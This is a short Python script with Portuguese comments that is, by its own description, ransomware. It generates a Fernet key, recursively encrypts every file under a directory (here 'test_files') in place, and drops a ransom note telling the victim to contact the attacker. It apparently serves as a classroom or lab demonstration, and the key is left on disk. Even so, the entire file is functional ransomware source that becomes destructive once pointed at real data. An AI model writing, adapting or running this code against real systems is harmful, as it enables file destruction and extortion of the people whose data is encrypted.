from cryptography.fernet import Fernet
import os

1#. Gerar uma chave de criptografia e salvar

def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_arquivo:
        chave_arquivo.write(chave)

#2. Carregar a chave salva

def carregar_chave():
    return open("chave.key", "rb").read()

#3. Criptografar um único arquivo

def criptografar_arquivo(caminho_arquivo, chave):
    f = Fernet(chave)
    with open(caminho_arquivo, "rb") as arquivo:
        dados = arquivo.read()
    dados_criptografados = f.encrypt(dados)
    with open(caminho_arquivo, "wb") as arquivo:
        arquivo.write(dados_criptografados)

#4. Encontrar arquivos para criptografar

def encontrar_arquivos(diretorio):
    arquivos_para_criptografar = []
    for raiz, _, arquivos in os.walk(diretorio):
        for arquivo in arquivos:
            caminho = os.path.join(raiz, arquivo)
            if arquivo != "TEste.py" and arquivo != "chave.key":
                arquivos_para_criptografar.append(caminho)
    return arquivos_para_criptografar

#5. mensagem de resgate

def criar_mensagem_resgate():
    with open("LEIA ISSO.txt", "w") as mensagem:
        mensagem.write("Seus arquivos foram criptografados!\n")
        mensagem.write("Para descriptografá-los, você precisa da chave de descriptografia.\n")
        mensagem.write("Entre em contato com o atacante para obter a chave.\n")

#6 Execução princi9pal

def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos_para_criptografar = encontrar_arquivos("test_files")
    for arquivo in arquivos_para_criptografar:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransomware executado com sucesso. Todos os arquivos foram criptografados.")

if __name__ == "__main__":
    main()